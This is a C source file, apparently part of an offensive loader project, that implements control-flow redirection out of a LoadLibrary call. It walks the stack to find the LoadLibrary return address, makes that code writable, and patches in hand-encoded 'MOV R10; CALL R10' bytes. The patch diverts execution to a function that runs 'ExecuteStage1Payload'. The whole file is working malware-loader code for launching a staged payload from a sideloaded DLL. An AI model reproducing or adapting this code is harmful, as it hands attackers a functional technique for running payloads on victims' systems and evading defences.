// control_flow.c — LoadLibrary Control Flow Redirection
// Source: https://github.com/TheEnergyStory/LoadLibraryControlFlowRedirection
// License: BSD-3-Clause
#include "global.h"

#ifdef ENABLE_CONTROL_FLOW_REDIRECT

LPVOID   g_lpSavedBytes = NULL;
UINT_PTR g_pReturnLoadLibrary = 0;
UINT_PTR g_pTargetAddress = 0;

typedef PVOID(__stdcall* PSYM_FUNCTION_TABLE_ACCESS64)(HANDLE, DWORD64);
typedef DWORD64(__stdcall* PSYM_GET_MODULE_BASE64)(HANDLE, DWORD64);
typedef struct {
    PSYM_FUNCTION_TABLE_ACCESS64 pSymFunctionTableAccess64;
    PSYM_GET_MODULE_BASE64       pSymGetModuleBase64;
} DbgHelpFunctions;

static BOOL GetDbgHelpFunctionPointers(DbgHelpFunctions* out) {
    if (!out) return FALSE;
    DebugLog("[CFR]   Loading dbghelp.dll...");
    HMODULE hDbg = LoadLibraryA("dbghelp.dll");
    if (!hDbg) {
        DebugLog("[CFR]   FAILED: LoadLibrary(dbghelp.dll)");
        return FALSE;
    }
    out->pSymFunctionTableAccess64 = (PSYM_FUNCTION_TABLE_ACCESS64)GetProcAddress(hDbg, "SymFunctionTableAccess64");
    out->pSymGetModuleBase64       = (PSYM_GET_MODULE_BASE64)GetProcAddress(hDbg, "SymGetModuleBase64");
    DebugLog("[CFR]   dbghelp.dll loaded, function pointers resolved");
    return (out->pSymFunctionTableAccess64 && out->pSymGetModuleBase64);
}

UINT_PTR GetLoadLibraryReturnAddress() {
    DebugLog("[CFR] --- GetLoadLibraryReturnAddress ---");
    DebugLog("[CFR]   Walking call stack to find LoadLibrary frame...");

    UINT_PTR result = 0;
    DbgHelpFunctions funcs;
    LPCSTR szLoadLibrary = "LoadLibrary";
    LPCSTR szLoadLibraries[] = { "LoadLibraryA", "LoadLibraryW", "LoadLibraryExA", "LoadLibraryExW" };

    HANDLE hProcess = GetCurrentProcess();
    HANDLE hThread  = GetCurrentThread();

    if (!GetDbgHelpFunctionPointers(&funcs)) return 0;

    CONTEXT context = { 0 };
    context.ContextFlags = CONTEXT_FULL;
    RtlCaptureContext(&context);
    DebugLog("[CFR]   RtlCaptureContext OK");

    if (!SymInitialize(hProcess, NULL, TRUE)) {
        DebugLog("[CFR]   FAILED: SymInitialize");
        return 0;
    }
    DebugLog("[CFR]   SymInitialize OK — symbols loaded");

    STACKFRAME64 sf = { 0 };
    sf.AddrPC.Offset    = context.Rip;    sf.AddrPC.Mode    = AddrModeFlat;
    sf.AddrFrame.Offset = context.Rsp;    sf.AddrFrame.Mode = AddrModeFlat;
    sf.AddrStack.Offset = context.Rsp;    sf.AddrStack.Mode = AddrModeFlat;

    int frameIdx = 0;
    const int MAX_FRAMES = 64;
    UINT_PTR prevPC = 0;

    while (frameIdx < MAX_FRAMES) {
        BOOL ok = StackWalk64(IMAGE_FILE_MACHINE_AMD64, hProcess, hThread, &sf, &context,
                              NULL, (void*)funcs.pSymFunctionTableAccess64,
                              (void*)funcs.pSymGetModuleBase64, NULL);
        if (!ok || sf.AddrPC.Offset == 0) break;
        if (sf.AddrPC.Offset == prevPC) break;
        prevPC = sf.AddrPC.Offset;

        CHAR buf[sizeof(SYMBOL_INFO) + 256];
        PSYMBOL_INFO pSym = (PSYMBOL_INFO)buf;
        pSym->SizeOfStruct = sizeof(SYMBOL_INFO);
        pSym->MaxNameLen = 255;
        DWORD64 disp = 0;
        LPCSTR name = "<Unknown>";
        if (SymFromAddr(hProcess, sf.AddrPC.Offset, &disp, pSym))
            name = pSym->Name;

        CHAR frameMsg[256];
        _snprintf_s(frameMsg, sizeof(frameMsg), _TRUNCATE,
            "[CFR]   Frame[%d]: %s (Ret=0x%llX)",
            frameIdx, name, (unsigned long long)sf.AddrReturn.Offset);
        DebugLog(frameMsg);
        frameIdx++;

        if (sf.AddrReturn.Offset == 0) {
            DebugLog("[CFR]   (bottom of stack)");
            break;
        }

        for (int i = 0; i < 4; i++) {
            if (strcmp(name, szLoadLibraries[i]) == 0) {
                result = sf.AddrReturn.Offset;
                CHAR foundMsg[256];
                _snprintf_s(foundMsg, sizeof(foundMsg), _TRUNCATE,
                    "[CFR]   >>> FOUND %s, return address = 0x%llX",
                    name, (unsigned long long)result);
                DebugLog(foundMsg);
                break;
            }
        }
        if (result) break;
    }

    if (frameIdx >= MAX_FRAMES)
        DebugLog("[CFR]   Stack walk hit max frame limit (64)");

    SymCleanup(hProcess);
    if (!result) DebugLog("[CFR]   LoadLibrary frame NOT found in call stack");
    DebugLog("[CFR] --- GetLoadLibraryReturnAddress DONE ---");
    return result;
}

LPVOID SaveOriginalBytes(LPCVOID lpAddr, SIZE_T cbSize) {
    CHAR msg[128];
    _snprintf_s(msg, sizeof(msg), _TRUNCATE,
        "[CFR] SaveOriginalBytes: %zu bytes at 0x%llX",
        cbSize, (unsigned long long)(UINT_PTR)lpAddr);
    DebugLog(msg);

    LPVOID lpFinal = malloc(cbSize);
    LPVOID lpTemp  = malloc(cbSize);
    if (!lpFinal || !lpTemp) { free(lpFinal); free(lpTemp); return NULL; }

    if (memcpy_s(lpTemp, cbSize, lpAddr, cbSize) != 0) { free(lpFinal); free(lpTemp); return NULL; }

    DWORD dwOld = 0, dwDummy = 0;
    if (!VirtualProtect(lpFinal, cbSize, PAGE_EXECUTE_READWRITE, &dwOld)) { free(lpFinal); free(lpTemp); return NULL; }
    errno_t err = memcpy_s(lpFinal, cbSize, lpTemp, cbSize);
    VirtualProtect(lpFinal, cbSize, dwOld, &dwDummy);
    free(lpTemp);
    if (err != 0) { free(lpFinal); return NULL; }

    DebugLog("[CFR] Original bytes saved OK");
    return lpFinal;
}

LPVOID SearchTargetAddress(LPCVOID lpStart) {
    DebugLog("[CFR] SearchTargetAddress: scanning for PUSH RAX; PUSH RSI pattern...");
    BYTE buf[32];
    if (memcpy_s(buf, sizeof(buf), lpStart, sizeof(buf)) != 0) return NULL;

    UINT_PTR addr = (UINT_PTR)lpStart;
    for (SIZE_T i = 0; i < sizeof(buf); i++) {
        if (buf[i] == 0x50 && i + 1 < sizeof(buf) && buf[i + 1] == 0x56) {
            CHAR msg[128];
            _snprintf_s(msg, sizeof(msg), _TRUNCATE,
                "[CFR] Target found at offset +%zu -> 0x%llX",
                i, (unsigned long long)addr);
            DebugLog(msg);
            return (LPVOID)addr;
        }
        addr++;
    }
    DebugLog("[CFR] Pattern NOT found");
    return NULL;
}

BOOL HookAtAddress(LPVOID lpPatch, LPVOID pTarget) {
    CHAR msg[256];
    _snprintf_s(msg, sizeof(msg), _TRUNCATE,
        "[CFR] HookAtAddress: patching 0x%llX -> redirect to 0x%llX",
        (unsigned long long)(UINT_PTR)lpPatch,
        (unsigned long long)(UINT_PTR)g_pTargetAddress);
    DebugLog(msg);

    DWORD dwOld;
    DebugLog("[CFR]   VirtualProtect(PAGE_EXECUTE_READWRITE)...");
    if (!VirtualProtect(lpPatch, 13, PAGE_EXECUTE_READWRITE, &dwOld)) {
        DebugLog("[CFR]   FAILED: VirtualProtect");
        return FALSE;
    }

    // MOV R10, <target>; CALL R10
    *(WORD*)((UINT_PTR)lpPatch) = 0xBA49;
    *(UINT_PTR*)((UINT_PTR)lpPatch + 2) = (UINT_PTR)g_pTargetAddress;
    *(BYTE*)((UINT_PTR)lpPatch + 10) = 0x41;
    *(BYTE*)((UINT_PTR)lpPatch + 11) = 0xFF;
    *(BYTE*)((UINT_PTR)lpPatch + 12) = 0xD2;
    DebugLog("[CFR]   Shellcode written: MOV R10, addr; CALL R10 (13 bytes)");

    DWORD dwDummy;
    VirtualProtect(lpPatch, 13, dwOld, &dwDummy);
    DebugLog("[CFR]   VirtualProtect restored, hook ACTIVE");
    return TRUE;
}

BOOL UnhookAtAddress(LPCVOID lpSaved, LPVOID lpPatch, SIZE_T cbSize) {
    DebugLog("[CFR] UnhookAtAddress: restoring original bytes");
    LPVOID lpTemp = malloc(cbSize);
    if (!lpTemp) return FALSE;
    if (memcpy_s(lpTemp, cbSize, lpSaved, cbSize) != 0) { free(lpTemp); return FALSE; }

    DWORD dwOld = 0, dwDummy = 0;
    if (!VirtualProtect(lpPatch, cbSize, PAGE_EXECUTE_READWRITE, &dwOld)) { free(lpTemp); return FALSE; }
    errno_t err = memcpy_s(lpPatch, cbSize, lpTemp, cbSize);
    VirtualProtect(lpPatch, cbSize, dwOld, &dwDummy);
    free(lpTemp);

    DebugLog("[CFR] Original bytes restored, hook REMOVED");
    return (err == 0);
}

extern void ExecuteStage1Payload(void);

VOID MainRedirectTargetFunction() {
    DebugLog("[CFR] === Control flow REDIRECTED — entering payload ===");
    ExecuteStage1Payload();
}

#endif
